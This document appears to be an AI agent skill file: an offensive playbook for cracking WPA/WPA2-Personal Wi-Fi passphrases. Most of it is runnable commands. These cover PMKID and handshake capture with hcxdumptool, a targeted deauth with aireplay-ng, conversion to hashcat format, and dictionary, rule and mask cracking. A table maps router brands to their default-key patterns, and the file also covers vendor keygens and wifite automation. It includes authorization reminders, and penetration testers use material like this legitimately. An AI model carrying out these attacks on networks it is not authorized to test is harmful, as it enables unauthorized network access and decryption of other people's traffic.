---
name: offensive-wpa2-psk
description: 'Attacks WPA/WPA2-Personal (PSK) Wi-Fi — the default encryption on nearly every
  consumer and SMB network. Covers the two capture paths (PMKID from the AP''s first
  handshake message with no client required, and the 4-way EAPOL handshake forced by a
  targeted deauth), conversion to hashcat''s hc22000 format with hcxpcapngtool, and offline
  GPU cracking with dictionary+rules, mask attacks for ISP default patterns, and vendor
  default-PSK generators (upc_keys and friends). Encodes the honesty gate: a captured
  handshake is crackable material, not a recovered password — the PSK is only "broken" when
  hashcat prints it. Use when the in-scope network is WPA2-PSK, when you have a handshake or
  PMKID to crack, or when a WPA3 transition-mode downgrade has yielded a WPA2 handshake.
  Activates for hcxdumptool, PMKID, 4-way handshake, EAPOL, hc22000, and hashcat -m 22000.

  '
domain: cybersecurity
subdomain: wireless-security
tags:
- WPA2
- PSK
- PMKID
- handshake
- wireless
- hashcat
- hcxdumptool
- wifite
- ATT&CK-T1040
- ATT&CK-T1110.002
- ATT&CK-T1557
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1040
- T1110.002
- T1557
related_skills:
- offensive-wifi-recon
- offensive-wpa3-sae
- offensive-deauth-disassoc
- offensive-wps
---
# Offensive: WPA/WPA2-PSK Attacks

## When to Use

Use this skill when an in-scope AP advertises **WPA2-Personal (PSK)** — AKM `00-0F-AC:2`, by
far the most common consumer/SMB mode. The 4-way handshake's PMKID and EAPOL frames contain
everything needed to crack the passphrase **offline**: no online guessing, no lockout, and
(with PMKID) not even a deauth. This is also the terminal step for a WPA3 transition-mode
downgrade — a client forced onto a WPA2 clone yields the same crackable handshake.

High-value targets: ISP-supplied routers with algorithmic default PSKs (often 8–10 digits or
derived from the SSID+serial), SMB APs with reused/weak passphrases, and any network where a
wordlist or mask realistically covers the keyspace. A 20+ character random PSK is, honestly,
not crackable — say so.

**Authorization:** capturing a handshake is passive, but forcing one with a deauth is active
and touches a device you do not own. Confirm the BSSID and any deauth are in written scope.

## Prerequisites

- A monitor-mode + injection adapter and the target's BSSID/channel (from `offensive-wifi-recon`).
- `hcxdumptool` + `hcxtools`, the `aircrack-ng` suite, and `hashcat` with a GPU.
- Wordlists (`rockyou.txt`, `weakpass_*`) and rules (`best64.rule`,
  `OneRuleToRuleThemAll.rule`) under `/usr/share/seclists` / `/usr/share/hashcat/rules`.
- Vendor keygens where relevant (`upc_keys`, etc.).

## The Crack Gate (read first — non-negotiable)

Grounding discipline for PSK work: **a capture is not a password.** The passphrase is only
recovered when `hashcat` prints a cracked line.

**NOT a result:**
- A valid EAPOL handshake or PMKID in your pcap — that is *material*, not a key.
- `hcxpcapngtool` writing a non-empty `hc22000` — conversion succeeded, cracking has not.
- A running `hashcat` job at 40% — it may exhaust the wordlist and recover nothing.

**IS a result:**
- A `hashcat` line showing `hash:PASSWORD`, confirmed by re-associating (or by decrypting
  captured traffic with the recovered PSK).

If the wordlist, rules, masks, and vendor keygens are all exhausted with no hit, the honest
outcome is "PSK not recovered — passphrase outside tested keyspace," not "WPA2 is secure" and
not "cracked." Report the effort and the residual strength.

## Workflow

### Step 1 — Set up and try PMKID first (no client needed)
```bash
sudo airmon-ng check kill && sudo airmon-ng start wlan0
sudo iw reg set US
echo "AA:BB:CC:DD:EE:FF" > targets.txt        # only BSSIDs you are authorized to attack
sudo hcxdumptool -i wlan0mon -o pmkid.pcapng \
  --enable_status=1 --filterlist_ap=targets.txt --filtermode=2
```
`--filtermode=2` restricts association attempts to your authorized list. Many APs leak the
PMKID to a single association request — no real client required.

### Step 2 — Convert and inspect
```bash
hcxpcapngtool -o hash.hc22000 pmkid.pcapng
# empty output => this AP does not yield a PMKID; go to Step 3.
```

### Step 3 — Capture a 4-way handshake (PMKID fallback)
```bash
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w handshake wlan0mon
# in a second shell, if a client is associated, nudge ONE client to reconnect:
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
```
Watch for `WPA handshake: AA:BB:CC:DD:EE:FF` in airodump's top-right. A single 5-deauth burst
at one client is enough — broadcast deauth is loud and trips WIDS. See
`offensive-deauth-disassoc`.

### Step 4 — Verify the capture is crackable
```bash
hcxpcapngtool -o hash.hc22000 handshake-01.cap
# Look for an M1+M2 (or better, M2+M3) pair reported as AUTHORIZED / EAPOL complete.
```
A partial handshake will silently fail to crack — recapture rather than waste GPU hours.

### Step 5 — Crack: dictionary + rules
```bash
hashcat -m 22000 hash.hc22000 /usr/share/seclists/Passwords/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule
# broader:
hashcat -m 22000 hash.hc22000 weakpass_4.txt -r /usr/share/hashcat/rules/OneRuleToRuleThemAll.rule
```

### Step 6 — Mask attacks for ISP default patterns
```bash
hashcat -m 22000 hash.hc22000 -a 3 ?d?d?d?d?d?d?d?d?d?d      # 10 digits (UPC/Vodafone-class)
hashcat -m 22000 hash.hc22000 -a 3 ?d?d?d?d?d?d?d?d          # 8 digits (some ZTE/D-Link)
hashcat -m 22000 hash.hc22000 -a 3 ?h?h?h?h?h?h?h?h          # 8 hex (some Linksys/Belkin)
```

### Step 7 — Vendor default-PSK generators
```bash
# ISP routers that derive the PSK from SSID prefix + serial (e.g. UPC-XXXXXXX):
upc_keys ESSID | hashcat -m 22000 hash.hc22000 -
# pipe any brand-specific keygen's candidate list straight into hashcat as a wordlist.
```

### Step 8 — (Optional) let wifite orchestrate
```bash
sudo wifite --kill -b AA:BB:CC:DD:EE:FF --dict /usr/share/seclists/Passwords/rockyou.txt
```
`wifite` chains capture→convert→crack and is handy for sweeps; the manual path above gives
you control over which client you deauth and which masks you run.

## Default-PSK / Mask Reference

| Router family | Common default keyspace | First attack to try |
|---------------|-------------------------|---------------------|
| UPC / Ziggo (UPC-XXXXXXX) | Algorithmic from SSID+serial | `upc_keys` generator |
| Vodafone / many EU ISPs | 10 decimal digits | `-a 3 ?d?d?d?d?d?d?d?d?d?d` |
| ZTE / D-Link (older) | 8 decimal digits | `-a 3 ?d?d?d?d?d?d?d?d` |
| Linksys / Belkin (older) | 8 hex | `-a 3 ?h?h?h?h?h?h?h?h` |
| SMB / user-set | Human passphrase | rockyou/weakpass + `OneRuleToRuleThemAll` |

## Validation Gate (before reporting)

1. **What did you actually recover?** Show the `hashcat` cracked line (`hash:PASSWORD`). A
   captured handshake, a full pcap, or a non-empty `hc22000` alone is not a recovered key.
2. **What does the victim lose?** The network PSK decrypts all WPA2 traffic and grants full
   L2 access → lateral movement into the LAN. Note whether that reaches anything in scope.
3. **Reproducible in scope?** The BSSID is live, the same capture path yields a crackable
   handshake, and the recovered PSK re-associates (or decrypts captured frames) for a second
   operator — all within the authorized SSID/area list.

## Key Concepts

| Term | Definition |
|------|-----------|
| **PMKID** | Pairwise Master Key ID in EAPOL message 1 — crackable without a connected client |
| **4-way handshake** | The WPA2 EAPOL exchange (M1–M4); M1+M2 carry the crackable MIC material |
| **hc22000** | hashcat mode-22000 hash-line format for both PMKID and EAPOL, from `hcxpcapngtool` |
| **PSK** | The Pre-Shared Key / passphrase; PBKDF2(SSID, passphrase) → PMK |
| **Mask attack** | Brute over a defined character pattern (`?d ?h ?a`) — ideal for default keyspaces |
| **OKC / 802.11r** | Key-caching / fast-roaming; the roamed PMK material is the same crack format |

## Tools & Systems

- **hcxdumptool** — targeted PMKID/handshake capture with an authorized-BSSID filter
- **hcxpcapngtool (hcxtools)** — convert and validate captures into `hc22000`
- **airodump-ng / aireplay-ng** — channel-pinned capture and single-client deauth
- **hashcat -m 22000** — the offline crack engine (dictionary, rules, masks)
- **upc_keys and vendor keygens** — algorithmic default-PSK candidate generation
- **wifite** — end-to-end automation across visible WPA2 targets

## Common Pitfalls

- **Declaring victory at the handshake.** Capture ≠ crack — the PSK is only recovered when
  hashcat prints it.
- **Cracking a partial handshake.** Verify M1+M2/EAPOL completeness first, or you burn GPU
  time on unbreakable input.
- **Broadcast deauth for the handshake.** One targeted 3–5 burst suffices; broadcast is a DoS
  signal that trips WIDS fast.
- **Ignoring PMF.** On a PMF-required AP the deauth in Step 3 silently fails — use PMKID or
  wait for a natural association.
- **Skipping masks/keygens.** ISP defaults fall to a targeted mask in minutes where rockyou
  never will — try them before a giant dictionary.
- **Calling an uncracked long PSK "secure."** Report it as "not recovered in tested keyspace,"
  quantify the effort, and note the residual strength.

## Related Skills & Chains

- **offensive-wifi-recon** — supplies the BSSID/channel/PMF/client data this attack needs.
- **offensive-wpa3-sae** — a transition-mode downgrade produces exactly this WPA2 handshake to crack.
- **offensive-deauth-disassoc** — the targeted deauth that forces a 4-way handshake.
- **offensive-wps** — when PSK cracking stalls, an exposed WPS PIN yields the PSK directly.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research (ZerBea/hcxtools, the 2018 PMKID disclosure, hashcat WPA mode 22000) and the
IEEE 802.11i / 802.11-2020 specifications.*
